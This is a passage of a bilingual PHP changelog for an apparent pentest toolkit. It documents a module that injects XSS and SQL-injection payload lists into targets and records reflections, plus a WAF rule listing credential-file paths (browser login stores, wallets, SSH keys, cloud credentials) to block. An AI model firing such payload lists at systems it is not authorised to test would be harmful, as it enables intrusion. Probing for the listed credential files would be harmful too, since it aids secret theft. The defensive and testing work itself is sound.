ditandai selesai untuk item token, rute, cutover, dan probe beserta tanggalnya.',
            'en' => 'The racoon tunnel <tunnel-id> now runs remotely managed. Two initial execution failures were fixed in ops/cf-tunnel-remote.py: the token reader now takes the last non-empty value (racoon-api.env held an accidental empty line ahead of the real token), and account-ID discovery gained fallbacks via the domainkamu.com zone and then the local tunnel credentials file (AccountID only) because the scoped token returns no account list. After the API token verified active, the script backed up the running configuration and PUT the six ingress rules exactly per the PRA-LAUNCH table (callbacks, root, and html2canvas to the blind lane 127.0.0.1:18081; racoon-host catch-all and waf host to http_status:404). The owner then filled the real TUNNEL_TOKEN from his own terminal (verified 180 chars with JWT shape, contents never displayed), and the cutover ran: the config-file cloudflared-racoon unit was disabled and stopped, cloudflared-racoon-remote enabled and started. Post-cutover verification: remote unit active with healthy QUIC/HTTP2 connection logs; public probes / = 200, /assets/vendor/html2canvas.min.js = 200, /p.php = 200, /dashboard, /racoon, and the waf host = 404. Rollback path remains available (the old config.yml is untouched; re-enable the old unit and disable the remote one). docs/PRA-LAUNCH.md marks the token, routes, cutover, and probe items done with dates.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'SecCollection hadir khusus di skyX, plugin WAF dapat rule canary-path',
            'en' => 'SecCollection gets a dedicated skyX panel, WAF plugin gains a canary-path rule',
        ],
        'body' => [
            'id' => 'Dua integrasi dari repo fork pemilik. Pertama, SecCollection (fork evlskyy/SecCollection dari ssl/SecCollection, koleksi wordlist dan payload ±483MB) dibawa ke skyX sebagai data eksternal: di-clone dangkal ke racoon-data/seccollection (direktori data yang memang tidak ikut rilis), path-nya diatur lewat setting seccollection_path di skyx/settings.json dengan default folder tersebut. Form skyX mendapat panel khusus SecCollection beraksen dengan badge dan info versi git live (branch@commit dari clone): pemilih berkategori Discovery & Fuzzing, Subdomains, Usernames, dan Passwords (common) berisi hingga 250 file per kategori lengkap ukuran berkasnya, yang di sisi server diresolusi dengan pemeriksaan containment realpath sebelum mengisi jalur wordlist untuk modul scan/subdomains yang sudah ada; input path manual tetap berfungsi sebagai override, dan modul vuln tool eksternal tidak menerima wordlist sehingga daftar Exploiting tidak dipaksakan di pemilih v1 ini. Kedua, ide canary dari a-better-antivirus (detektor infostealer endpoint berbasis file umpan, Go/GPL-3.0) diambil idenya saja ke plugin racoonwan-waf sebagai rule canary-credential-path yang memblokir probe ke path milik kredensial (Login Data, Web Data, key4.db, logins.json, wallet.dat, .kdbx, id_rsa/id_ed25519, .aws/credentials, filezilla.xml, /tdata/) dengan label di tab Kebijakan; kode ABA sendiri tidak dibundel (perannya deteksi proses lokal, bukan inspeksi HTTP, dan instalasinya terpisah di luar racoon lewat installer resmi bertanda tangan yang sudah ditinjau). Kunci i18n skyx.seccollect_* ditambahkan ID+EN (paritas 1145/1145). Uji: screenshot Chromium headless halaman skyX menunjukkan panel SecCollection berbadge fork evlskyy/SecCollection · id-docs@610282f; job scan sungguhan ke origin sendiri dengan file Subdomains/Small/top-100.txt dari picker tersimpan berwordlist ter-resolve absolut dan selesai Done; curl melalui :18082 ke path Login Data dibalas 403 canary-credential-path sementara dashboard normal tetap 302; plugin hasil salin ke plugins-src sinkron dengan yang hidup; smoke Docker memuat kode baru dan seed plugin terkonfirmasi ada di volume data segar; status 18 OK; user uji, job uji, dan fixture dibersihkan.',
            'en' => 'Two integrations from the owner forked repos. First, SecCollection (fork evlskyy/SecCollection from ssl/SecCollection, a ±483MB wordlist/payload collection) joins skyX as external data: shallow-cloned into racoon-data/seccollection (the data directory that never ships), its path configurable via the seccollection_path setting in skyx/settings.json defaulting to that folder. The skyX form gained a dedicated SecCollection panel with an accent badge and live git version info (branch@commit from the clone): a grouped picker for Discovery & Fuzzing, Subdomains, Usernames, and Passwords (common) with up to 250 files per category including sizes, resolved server-side with a realpath containment check before feeding the existing wordlist slot for the scan/subdomains modules; the manual path input still works as override, and since the external vuln tool accepts no wordlist, Exploiting lists are deliberately not forced into this v1 picker. Second, the canary idea from a-better-antivirus (an endpoint infostealer detector based on bait files, Go/GPL-3.0) was taken as an idea only into the racoonwan-waf plugin as a canary-credential-path rule blocking probes for credential-file paths (Login Data, Web Data, key4.db, logins.json, wallet.dat, .kdbx, id_rsa/id_ed25519, .aws/credentials, filezilla.xml, /tdata/) with a matching Policies tab label; ABA code itself is not bundled (its job is local-process detection, not HTTP inspection, and its install stays separate outside racoon via the reviewed signed official installer). New skyx.seccollect_* i18n keys added for ID+EN (parity 1145/1145). Test: a headless Chromium screenshot of skyX shows the SecCollection panel badged fork evlskyy/SecCollection · id-docs@610282f; a real scan job against our own origin picked Subdomains/Small/top-100.txt and stored the resolved absolute wordlist path, finishing Done; a curl through :18082 to a Login Data path gets 403 canary-credential-path while normal dashboard traffic stays 302; the plugin copy in plugins-src matches the live one; the Docker smoke test serves the new code and confirms the plugin seeded into a fresh data volume; status 18 OK; test user, test job, and fixtures cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Modul payload-test menyalakan daftar Exploiting SecCollection',
            'en' => 'payload-test module lights up the SecCollection Exploiting lists',
        ],
        'body' => [
            'id' => 'Daftar Exploiting SecCollection kini berfungsi penuh di skyX sebagai modul baru payload-test, karena tool vuln eksternal di /opt/skyX tidak menerima opsi wordlist/payload sama sekali (cmd_vuln hanya menerima target, threads, verbose). Worker skyx_worker.py mendapat runner khusus run_payload_test_job: membaca baris-baris daftar (maksimal 500), mengirim tiap payload sebagai nilai parameter q ke target dengan timeout 8 detik, mencatat status dasar target, dan menulis payload-test.json berisi tested/reflected/errors beserta payload yang terpantul verbatim; dispatch main() dan penyimpanan job mengikuti pola recon. Di skyx.php, payload-test ditambahkan ke konstanta SKYX_COMMANDS (tanpa ini POST modul baru ditolak validasi — ditemukan dan diperbaiki saat uji pertama), resolusi picker SecCollection diperluas mencakupi modul ini, validasi berkas wordlist disamakan jalurnya, dan form mendapat opsi modul Tes payload: refleksi beserta seksi opsinya sendiri (wordlist manual tetap bisa dipakai). Kategori picker ditambah Exploiting XSS dan Exploiting SQL injection dari clone SecCollection; kunci i18n baru ID+EN (paritas 1149/1149) termasuk pembaruan teks hint pemilih. Rule canary-credential-path yang ditambahkan sebelumnya ke plugin racoonwan-waf juga terverifikasi hidup: request ke path Login Data dibalas 403 canary-credential-path sedangkan dashboard normal tetap 302, dan salinan plugin di plugins-src disinkronkan. Uji: job payload-test sungguhan ke origin sendiri dengan file Exploiting/XSS/XSS-Somdev.txt dari picker tersimpan berwordlist ter-resolve absolut ke dalam clone, tested 22 payload (persis jumlah baris file), reflected 0 (halaman login memang tidak memantulkan parameter q), errors 0, status done; smoke Docker memuat kode baru; status 18 OK; job uji, user uji, dan fixture dibersihkan. Soal ABA: installer resmi Linux (download bertanda tangan ed25519, verifikasi ulang sebagai root, lalu sudo aba install) sudah ditinjau isinya, tetapi pemasangannya tetap tindakan terminal pemilik sendiri di luar racoon — tidak dibundel ke paket publik karena lisensi GPL-3.0 binary-nya dan perannya yang memang lapisan endpoint terpisah; catatan ini ditambahkan ke bagian secret/eksternal docs/PRA-LAUNCH.md.',
            'en' => 'The SecCollection Exploiting lists now fully work in skyX as the new payload-test module, because the external /opt/skyX vuln tool accepts no wordlist/payload option at all (cmd_vuln takes only target, threads, verbose). skyx_worker.py gained a dedicated run_payload_test_job runner: it reads list lines (capped at 500), sends each payload as the q parameter value to the target with an 8s timeout, records the target baseline status, and writes payload-test.json with tested/reflected/errors plus verbatim-reflected payloads; main() dispatch and job persistence follow the recon pattern. In skyx.php, payload-test was added to the SKYX_COMMANDS constant (without it, POSTs for the new module were rejected by validation — found and fixed on first test), picker resolution was extended to cover this module, wordlist file validation shares the same path, and the form gained a Payload test: reflection module option with its own options section (manual wordlist still works). Picker categories gained Exploiting XSS and Exploiting SQL injection from the SecCollection clone; new i18n keys for ID+EN (parity 1149/1149) including updated picker hint text. The canary-credential-path rule added earlier to the racoonwan-waf plugin was also verified live: requests to a Login Data path get 403 canary-credential-path while normal dashboard traffic stays 302, and the plugin copy in plugins-src was synced. Test: a real payload-test job against our own origin picked Exploiting/XSS/XSS-Somdev.txt and stored the resolved absolute wordlist path, tested 22 payloads (exactly the file line count), reflected 0 (the login page rightly does not reflect q), errors 0, status done; the Docker smoke test serves the new code; status 18 OK; test job, test user, and fixtures cleaned up. On ABA: the official Linux installer (ed25519-signed downloads, re-verified as root, then sudo aba install) was reviewed end to end, but installing it remains the owner own terminal action outside racoon — it is not bundled into the public package (GPL-3.0 binary, and its role is a separate endpoint layer); this note was added to the secrets/external section of docs/PRA-LAUNCH.md.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Alur picker SecCollection: panel kontekstual dan modul menyesuaikan pilihan',
            'en' => 'SecCollection picker flow: contextual panel and module follows the pick',
        ],
        'body' => [
            'id' => 'Alur setelah memilih dari daftar SecCollection dirapikan agar pilihan tidak pernah diam-diam tidak berdampak. Panel SecCollection kini hanya tampil untuk modul yang benar-benar memakai wordlist (scan, subdomains, payload-test) — server-side maupun lewat sync() JavaScript yang sudah ada, dengan panel disembunyikan untuk modul lain seperti list-scans yang tidak membaca wordlist. Memilih berkas Exploiting saat modul aktif bukan pemakai wordlist otomatis memindahkan modul ke payload-test; memilih berkas kategori lain memindahkannya ke scan; dan baris hijau monospaced di bawah picker langsung menampilkan path ter-resolve (→ seccollection/<dir>/<file>) dari atribut data-path tiap opsi, diperbarui setiap pilihan berubah dan saat halaman dimuat. Resolusi server-side dan pengiriman wordlist ke worker tidak berubah dari sebelumnya. Uji: screenshot Chromium headless halaman skyX dengan file XSS-Somdev.txt terpilih menunjukkan panel tampil dan baris path ter-resolve tampil benar; seluruh script inline lolos node --check; job payload-test sebelumnya tetap menjadi bukti jalur POST-nya.',
            'en' => 'The flow after picking from the SecCollection list was tidied so a pick can never silently do nothing. The SecCollection panel now only shows for modules that actually consume a wordlist (scan, subdomains, payload-test) — both server-side and via the existing sync() JavaScript, with the panel hidden for modules like list-scans that ignore wordlists. Picking an Exploiting file while an unused module is active automatically switches the module to payload-test; picking another category switches to scan; and a green monospaced line under the picker immediately shows the resolved path (→ seccollection/<dir>/<file>) from each option data-path attribute, refreshed on every change and on page load. Server-side resolution and worker wordlist delivery are unchanged from before. Test: a headless Chromium screenshot of skyX with XSS-Somdev.txt picked shows the panel visible and the resolved-path line rendered correctly; all inline scripts pass node --check; the earlier payload-test job remains the POST-path proof.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Picker SecCollection memilihkan modul yang tepat secara otomatis',
            'en' => 'SecCollection picker auto-selects the right module',
        ],
        'body' => [
            'id' => 'Pemetaan kategori SecCollection ke modul penginjeksinya kini otomatis dan eksplisit. File Exploiting (XSS/SQL injection) selalu memakai modul payload-test — worker skyX sendiri yang menyuntikkan tiap payload sebagai parameter q dan mencatat refleksi verbatim — sedangkan Discovery & Fuzzing, Subdomains, Usernames, dan Passwords memakai jalur wordlist -w pada modul scan (atau tetap di subdomains bila modul itu yang aktif). Handler change pada picker yang semula hanya berpindah dari modul yang tidak relevan kini juga berpindah antar pasangan cocok-tidak-cocok yang berlawanan (scan aktif lalu pilih Exploiting menjadi payload-test; payload-test aktif lalu pilih kategori non-Exploiting menjadi scan), memakai ulang sync() yang ada untuk seksi opsi dan status panel. Uji: enam kasus perpindahan modul (list-scans dan scan dengan file Exploiting, payload-test dengan file Discovery, subdomains tetap subdomains, scan dengan Discovery tetap scan, tanpa pilihan tetap) lolos pada replika logika handler, script inline hasil render lolos node --check, dan php -l bersih.',
            'en' => 'The SecCollection category-to-module mapping is now automatic and explicit. Exploiting files (XSS/SQL injection) always use the payload-test module — the skyX worker itself injects each payload as the q parameter and records verbatim reflections — while Discovery & Fuzzing, Subdomains, Usernames, and Passwords use the -w wordlist path on the scan module (or stay on subdomains when that module is active). The picker change handler, which previously only switched away from inapplicable modules, now also switches between mismatched pairs (scan active then pick Exploiting becomes payload-test; payload-test active then pick a non-Exploiting category becomes scan), reusing the existing sync() for option sections and panel state. Test: six module-switch cases (list-scans and scan with Exploiting files, payload-test with a Discovery file, subdomains staying subdomains, scan with Discovery staying scan, no pick staying put) pass on a replica of the handler logic, rendered inline scripts pass node --check, and php -l is clean.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Engine skyX mendeteksi katalog SecCollection sendiri, payload-test konkuren streaming',
            'en' => 'The skyX engine auto-detects the SecCollection catalog, payload-test streams concurrently',
        ],
        'body' => [
            'id' => 'Sesuai keputusan pemilik bahwa tools harus berfungsi nyata untuk pentest bug bounty legal dan lab komunitas — bukan placeholder visual — modul deteksi SecCollection kini hidup di engine skyX, bukan daftar kategori hardcode di UI. File baru seccollection.py di root repo memindai direktori data SecCollection (setting seccollection_path atau default racoon-data/seccollection) dan mengelompokkan daftar yang benar-benar ada di disk: Exploiting per subdirektori, Discovery-and-Fuzzing per subdirektori, Subdomains/Small+Medium, Usernames/Common, dan Passwords/Common-and-top (kategori sensitif seperti Dumps tidak pernah ditawarkan); resolusi berkas selalu containment-check di dalam grupnya. Runner payload-test ditulis ulang: bila job tidak membawa path wordlist yang valid, ia me-resolve sendiri kunci seccollect (grup|relpath) lewat modul itu; pengiriman payload kini konkuren dengan ThreadPoolExecutor (threads dari job, maks 20) dan log job ditulis streaming sejak detik pertama — baris start, baseline, progress tiap 10, baris [EXPLOIT] per refleksi, baris ERROR per kegagalan fetch, dan baris Complete di akhir — sehingga konsol terminal dan chip deteksi UI (yang mengklasifikasi berdasar kata kunci EXPLOIT/ERROR/Complete) bergerak nyata selama job berjalan, bukan hanya di akhir. Picker di skyx.php kini membangun katalog yang sama secara otomatis (cerminan PHP dari discover() Python) dengan total daftar terdeteksi di badge panel, nilai opsi memakai relpath penuh, resolusi server memeriksa keanggotaan grup, dan spec job ikut menyimpan kunci seccollect. Job payload-test lama yang sedang berjalan saat perbaikan dibuat tetap memakai kode yang sudah termuat di prosesnya sampai selesai; job-job berikutnya langsung memakai engine baru karena antrian men-spawn skyx_worker.py per job. Uji: discover() Python menemukan 22 grup/529 berkas dan resolve traversal ditolak; runner langsung terhadap origin sendiri selesai sukses dengan tested=22 dan log streaming lengkap; job UI lewat picker Exploiting XSS tersimpan berwordlist ter-resolve ke clone dan Done disertai baris log streaming; screenshot Chromium headless menunjukkan badge 529 daftar terdeteksi; paritas i18n 1150/1150; user uji, job uji, dan fixture dibersihkan.',
            'en' => 'Per the owner decision that the tools must genuinely work for legal bug-bounty pentesting and community labs — not placeholders — SecCollection detection now lives in the skyX engine instead of hardcoded UI categories. The new seccollection.py at the repo root scans the SecCollection data directory (seccollection_path setting or the racoon-data/seccollection default) and groups whatever lists actually exist on disk: Exploiting per subdirectory, Discovery-and-Fuzzing per subdirectory, Subdomains/Small+Medium, Usernames/Common, and Passwords/Common-and-top (sensitive categories like Dumps are never offered); file resolution is always containment-checked inside its group. The payload-test runner was rewritten: if a job carries no valid wordlist path it resolves its seccollect key (group|relpath) through that module itself; payloads are now sent concurrently via ThreadPoolExecutor (job threads, max 20) and the job log streams from the first second — start and baseline lines, progress every 10, an [EXPLOIT] line per reflection, an ERROR line per failed fetch, and a Complete summary line — so the terminal console and its keyword-classified detection chips move live during the run instead of only at the end. The skyx.php picker now builds the identical auto-discovered catalog (a PHP mirror of discover()) with the detected total in the panel badge, option values carry full relative paths, server resolution verifies group membership, and the job spec also stores the seccollect key. The owner payload-test job still running during this change keeps its already-loaded old code until it finishes; subsequent jobs use the new engine immediately because the queue spawns skyx_worker.py per job. Test: Python discover() finds 22 groups/529 files and rejects traversal resolution; a direct runner call against our own origin completes with tested=22 and full streaming log lines; a UI-submitted job via the Exploiting XSS picker stores the resolved clone path and finishes Done with streaming log lines; a headless Chromium screenshot shows the 529-lists-detected badge; i18n parity 1150/1150; test user, test job, and fixtures cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Job skyX bisa dibatalkan: tombol Batalkan, Ctrl+C, dan worker kooperatif',
            'en' => 'skyX jobs can be cancelled: Cancel button, Ctrl+C, and a cooperative worker',
        ],
        'body' => [
            'id' => 'Kekurangan fungsi nyata yang ditemukan dari modal konsol: job yang sedang berjalan tidak punya cara membatalkan dari UI, sehingga terlihat seperti visual belaka. Kini ada pembatalan kooperatif ujung ke ujung. Di skyx.php, handler POST cancel_job memvalidasi id job lalu menyentuh berkas <id>.stop di direktori jobs; konsol terminal mendapat tombol Batalkan (Ctrl+C) yang hanya tampil saat status queued/running, dan pintasan keyboard Ctrl+C/Cmd+C di modal mengirimkan form yang sama (diabaikan saat fokus di input teks agar menyalin teks tidak terpemicu). Di skyx_worker.py, helper _stop_requested memeriksa berkas stop tersebut: runner payload-test membatalkan futures yang belum jalan, menulis laporan parsial dengan cancelled=true, mencatat baris berhenti di log, dan menyelesaikan job berstatus cancelled; jalur job eksternal yang semula menunggu proc.wait(timeout=MAX_RUN) sekali jalan kini polling tiap 0,5 detik dan pada permintaan batal mematikan grup proses anak dengan SIGTERM lalu SIGKILL, mencatat baris cancelled ke log, dan menutup job sebagai cancelled tanpa memproses laporan akhir. Label dan kelas status Dibatalkan ditambahkan di UI. Sekalian dua kerapuhan stream diperbaiki setelah terbukti dari screenshot pengguna: endpoint skyx_stream.php kini me-retry pembacaan JSON job beberapa kali (toleran race penulisan dari worker/queue) dan mengenali cancelled sebagai status tuntas, sedangkan poller JS tidak lagi menampilkan pesan gagal membaca aliran pada kegagalan pertama — pesan itu baru muncul setelah empat kegagalan berurutan dan sembuh otomatis saat stream pulih; penanda finished di setStatus juga kini mencakup cancelled. Uji langsung: job payload-test threads=1 melawan server lambat lokal (0,4 detik/request, 277 payload) terkonfirmasi berstatus running lewat endpoint stream di tengah jalan, lalu POST cancel_job membuatnya berstatus cancelled dalam ±3 detik dengan log berhenti tercatat dan laporan parsial cancelled=true tested=8; job selesai normal sebelum sempat dibatalkan pada percobaan pertama yang terlalu cepat juga tercatat sebagai done apa adanya. Status host tetap 18 OK; user dan job uji dibersihkan.',
            'en' => 'A real missing function found from the console modal: running jobs had no way to cancel from the UI, so they looked purely visual. There is now end-to-end cooperative cancellation. In skyx.php, the cancel_job POST handler validates the job id and touches a <id>.stop file in the jobs directory; the terminal console gained a Cancel (Ctrl+C) button shown only while queued/running, and a Ctrl+C/Cmd+C keyboard shortcut in the modal submits the same form (ignored while typing in text inputs so copying text never triggers it). In skyx_worker.py, the _stop_requested helper polls for that stop file: the payload-test runner cancels pending futures, writes a partial report with cancelled=true, logs the stop, and finishes the job as cancelled; the external-job path, which previously blocked in a single proc.wait(timeout=MAX_RUN), now polls every 0.5s and on a stop request terminates the child process group (SIGTERM, then SIGKILL), logs the cancellation, and closes the job as cancelled without final report processing. A Cancelled status label/class was added to the UI. Two stream fragilities were also hardened after being proven by a user screenshot: skyx_stream.php now retries reading the job JSON a few times (tolerant of worker/queue write races) and treats cancelled as a terminal status, while the JS poller no longer flashes the stream-failed text on the first transient error — it only appears after four consecutive failures and clears on recovery; setStatus finished detection also includes cancelled. Live test: a threads=1 payload-test job against a local slow server (0.4s/request, 277 payloads) confirmed running via the stream endpoint mid-run, then a cancel_job POST flipped it to cancelled within ~3s with the stop logged and a partial cancelled=true report (tested=8); a first attempt where the job finished before the cancel landed was correctly recorded as done. Host status stays 18 OK; test user and jobs cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Halaman skyX lebih bersih dan tugas terakhir bisa dihapus',
            'en' => 'Cleaner skyX page and deletable recent jobs',
        ],
        'body' => [
            'id' => 'Penyederhanaan tampilan skyX sesuai permintaan. Judul halaman SKYX · RACOON yang memenuhi laman dihapus: layout_header kini menerima parameter showPageTitle (default true, tidak mengubah halaman lain) dan panggilan skyX melewatkan false, sehingga pagehead tidak dirender di halaman ini sementara judul tab browser tetap. Dua teks dihapus dari halaman: kotak notice skyProxy lokal aktif/nonaktif di bawah logo, dan teks status Aktif: semua tugas skyX berjalan di samping tombol master. Halaman kini langsung membuka logo, subtitle, tombol master, lalu form. Tabel Tugas Terakhir mendapat fungsi hapus sungguhan: tombol Hapus dengan konfirmasi di samping Detail pada baris yang sudah selesai/gagal/dibatalkan (job queued/running tidak ditawarkan hapus), handled POST delete_job dengan csrf_check yang menghapus berkas job, log, stop-file, dan seluruh direktori laporannya setelah memvalidasi id dan menolak status aktif. Kunci i18n skyx.delete_job/delete_confirm ditambahkan ID+EN (paritas 1154/1154). Uji: screenshot Chromium headless halaman skyX menunjukkan tanpa heading besar, tanpa notice proxy, tanpa teks status master, dan tombol Hapus di baris-baris selesai; job uji payload-test yang dibuat lalu dihapus lewat tombol tersebut terverifikasi berkas job/log/laporannya hilang semua; php -l bersih untuk skyx.php, layout.php, dan i18n; status host 18 OK; user uji dan fixture dibersihkan.',
            'en' => 'skyX page simplification as requested. The page-filling SKYX · RACOON heading was removed: layout_header now accepts a showPageTitle parameter (default true, other pages unchanged) and the skyX call passes false, so no pagehead is rendered on this page while the browser tab title stays. Two texts were deleted from the page: the local-skyProxy active/inactive notice box under the logo, and the Active: all skyX jobs running status text next to the master toggle. The page now opens straight with the logo, subtitle, master toggle, then the form. The Recent Jobs table gained a real delete function: a Delete button with confirmation next to Detail on finished/failed/cancelled rows (queued/running jobs are not offered deletion), handled by a csrf-checked delete_job POST that validates the id and removes the job file, log, stop file, and whole report directory after refusing active statuses. New i18n keys skyx.delete_job/delete_confirm for ID+EN (parity 1154/1154). Test: a headless Chromium screenshot of skyX shows no big heading, no proxy notice, no master status text, and Delete buttons on finished rows; a test payload-test job created then deleted through that button verified all its job/log/report files gone; php -l clean for skyx.php, layout.php, and i18n; host status 18 OK; test user and fixtures cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Dropdown skyX membuka menyamping',
            'en' => 'skyX dropdowns open sideways',
        ],
        'body' => [
            'id' => 'Dropdown native pada Modul dan daftar SecCollection diganti widget kustom yang membuka panel menyamping ke kanan dari tombolnya, sehingga tidak lagi menutupi laman ke atas/bawah seperti menu select bawaan browser. Select asli tetap berada di DOM (disembunyikan secara visual oleh JS, tetap dapat dikirim form): klik opsi pada panel mengatur selectedIndex select lalu memicu event change, sehingga seluruh logika sinkronisasi lama (tampilan opsi per modul, auto-switch modul dari pilihan SecCollection, dan baris path terpilih) berjalan tanpa perubahan. Panel SecCollection mempertahankan pengelompokan optgroup sebagai heading grup dan dapat digulir (maks 440px/72vh) untuk 529 daftar. Widget mendukung keyboard (Enter/Space/ArrowDown untuk membuka, ArrowUp/Down/Home/End untuk berpindah, Escape untuk menutup), menutup panel lain saat satu dibuka, menutup saat klik di luar, menandai opsi terpilih dengan centang, dan menyelaraskan teks trigger saat nilai select diubah secara programatis oleh handler SecCollection melalui window.__skyxSideRefresh yang dipanggil di akhir sync(). Pada layar sempit (<=980px) panel jatuh ke bawah trigger agar tidak meluber viewport. Uji: screenshot Chromium headless menunjukkan panel Modul dan panel SecCollection sama-sama terbuka menyamping dari tombolnya dengan opsi terpilih tercentang; klik otomatis pada opsi Tes payload terbukti mengubah nilai select asli menjadi payload-test dan teks trigger ikut berubah; php -l dan node --check untuk kedua script inline bersih; status host 18 OK; user dan fixture uji dibersihkan.',
            'en' => 'The native dropdowns for Module and the SecCollection list were replaced with a custom widget whose panel opens sideways to the right of its trigger, so it no longer covers the page upward/downward like the browser-built select menu. The real select stays in the DOM (hidden visually by JS, still submitted with the form): clicking a panel option sets the select selectedIndex and fires a change event, so all existing sync logic (per-module option panels, module auto-switching from a SecCollection pick, and the resolved-path line) runs unchanged. The SecCollection panel keeps optgroup grouping as group headings and scrolls (max 440px/72vh) through all 529 lists. The widget supports the keyboard (Enter/Space/ArrowDown to open, ArrowUp/Down/Home/End to move, Escape to close), closes the other panel when one opens, closes on outside click, marks the selected option with a check, and re-syncs the trigger text when the SecCollection handler changes a select programmatically via window.__skyxSideRefresh called at the end of sync(). On narrow screens (<=980px) the panel drops below the trigger so it cannot overflow the viewport. Test: headless Chromium screenshots show both the Module panel and the SecCollection panel opening sideways from their triggers with the selected option checked; an automated click on the Tes payload option proved the real select value becomes payload-test and the trigger text follows; php -l and node --check clean for both inline scripts; host status 18 OK; test user and fixtures cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Fungsi refleksi payload hidup di dalam skyXSS⁵ sebagai fase patch',
            'en' => 'Payload reflection now lives inside skyXSS⁵ as the patch phase',
        ],
        'body' => [
            'id' => 'Fungsi Tes payload: refleksi kini menjadi peran di dalam modul skyXSS⁵ (recon), bukan hanya modul mandiri. Di worker, inti injeksinya diekstrak menjadi execute_payload_reflection(job, report_dir, log, target, phase) yang mengembalikan (result, status): engine meng-approve daftar sebelum dipakai (path manual yang berkasnya ada, atau kunci SecCollection yang diresolve seccollection.resolve_key dengan containment traversal-safe), membaca maks 500 baris, lalu menginject tiap baris sebagai parameter q secara konkuren dengan log streaming approve/start/progress/ERROR/[EXPLOIT]/Complete dan laporan payload-test.json; modul payload-test mandiri kini hanya wrapper tipis run_payload_test_job di atas inti yang sama sehingga perilakunya tidak berubah. Di akhir rantai run_recon_job, fase skyxss_patch berjalan dengan inti yang sama: targetnya host live pertama hasil recon (fallback URL target), hasilnya tercatat sebagai langkah terakhir di tabel Langkah alat recon (count=payload terpantul, note berisi tested/errors/source/file), chip Refleksi patch di ringkasan, field job payload_tested/payload_reflected/skyxss_patch_report, dan pembatalan (Ctrl+C) pada fase ini menutup job sebagai cancelled dengan laporan parsial; tanpa daftar terpilih fase berstatus skipped dan rantai recon lama berjalan apa adanya. Di skyx.php, cabang submit recon tidak lagi me-reset threads/wordlist: threads divalidasi 1-64, pilihan SecCollection diresolve dan divalidasi containment seperti modul lain (ditolak bila path manual tak terbaca), panel SecCollection berlaku juga untuk recon (server + scApplicable), memilih daftar Exploiting saat berada di skyXSS⁵ tidak lagi memaksa pindah ke payload-test, dan panel opsi recon mendapat field Thread + Daftar kata dengan hint fase patch yang baru (i18n ID+EN, paritas 1156/1156). Uji langsung: harness Python memanggil execute_payload_reflection melawan server echo lokal dengan kunci Exploiting/XSS/XSS-Somdev.txt menghasilkan status done, source=seccollection, tested=22 reflected=22 errors=0 dengan baris approve dan Complete tercatat serta payload-test.json tertulis; kunci traversal langsung ditolak (failed, source=seccollection-invalid, tested=0); wrapper payload-test lama tetap done tested=3 reflected=3; screenshot Chromium headless menunjukkan modul skyXSS⁵ dengan panel SecCollection terlihat, XSS-Somdev terpilih + baris path seccollection/, opsi Thread/Daftar kata tampil, dan uji DOM membuktikan memilih daftar Exploiting di skyXSS⁵ mempertahankan MOD=recon; php -l dan py_compile bersih; status host 18 OK; user dan fixture uji dibersihkan.',
            'en' => 'The Payload test: reflection function is now a role inside the skyXSS⁵ (recon) module, not only a standalone module. In the worker its injection core was extracted into execute_payload_reflection(job, report_dir, log, target, phase) returning (result, status): the engine approves the list before use (a manual path that exists, or a SecCollection key resolved by seccollection.resolve_key with traversal-safe containment), reads up to 500 lines, then injects each line as the q parameter concurrently with streamed approve/start/progress/ERROR/[EXPLOIT]/Complete log lines and a payload-test.json report; the standalone payload-test module is now a thin run_payload_test_job wrapper over the same core, so its behavior is unchanged. At the end of the run_recon_job chain the skyxss_patch phase runs that same core: its target is the first live host found by recon (falling back to the target URL), and its result appears as the last step in the recon Tool steps table (count=reflected payloads, note=tested/errors/source/file), as a Patch reflections chip in the summary, in job fields payload_tested/payload_reflected/skyxss_patch_report, and cancelling (Ctrl+C) during this phase closes the job as cancelled with a partial report; with no list selected the phase is skipped and the old recon chain runs unchanged. In skyx.php the recon submit branch no longer resets threads/wordlist: threads are validated 1-64, a SecCollection pick is resolved and containment-validated like in the other modules (rejected when a manual path is unreadable), the SecCollection panel also applies to recon (server-side and scApplicable), picking an Exploiting list while on skyXSS⁵ no longer forces a switch to payload-test, and the recon options panel gained Thread + Wordlist fields with a new patch-phase hint (ID+EN i18n, parity 1156/1156). Live test: a Python harness calling execute_payload_reflection against a local echo server with the Exploiting/XSS/XSS-Somdev.txt key produced status done, source=seccollection, tested=22 reflected=22 errors=0 with approve and Complete lines logged and payload-test.json written; a traversal key was refused outright (failed, source=seccollection-invalid, tested=0); the old payload-test wrapper still finished done with tested=3 reflected=3; a headless Chromium screenshot shows the skyXSS⁵ module with the SecCollection panel visible, XSS-Somdev selected plus its seccollection/ path line, Thread/Wordlist options shown, and a DOM test proving an Exploiting pick on skyXSS⁵ keeps MOD=recon; php -l and py_compile clean; host status 18 OK; test user and fixtures cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Modul mandiri Tes payload dihapus, perannya penuh di skyXSS⁵',
            'en' => 'Standalone Payload test module removed, its role fully in skyXSS⁵',
        ],
        'body' => [
